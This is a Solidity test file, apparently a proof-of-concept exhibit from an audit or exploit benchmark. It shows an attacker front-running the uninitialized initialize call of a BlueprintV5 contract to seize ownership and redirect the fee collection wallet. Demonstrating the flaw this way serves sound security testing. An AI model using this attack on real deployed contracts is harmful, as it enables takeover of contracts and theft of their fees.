// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Exploit_230_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        uint256 pk = 0xB0B;
        address attacker = vm.addr(pk);
        _attacker(attacker);

        // Simulate a freshly deployed, not-yet-initialized proxy/implementation.
        BlueprintV5 fresh = new BlueprintV5();
        _protocol(address(fresh));

        // Attacker front-runs initialization.
        vm.prank(attacker);
        bool ok = _bypass(
            "initializeFrontRun",
            address(fresh),
            abi.encodeWithSelector(BlueprintV5.initialize.selector)
        );
        assertTrue(ok, "initialize front-run failed");
        assertEq(fresh.owner(), attacker, "attacker did not become owner");

        // Confirm control by changing the fee collection wallet.
        vm.prank(attacker);
        fresh.setFeeCollectionWalletAddress(attacker);
        assertEq(fresh.feeCollectionWalletAddress(), attacker, "fee wallet not attacker-controlled");
    }
}
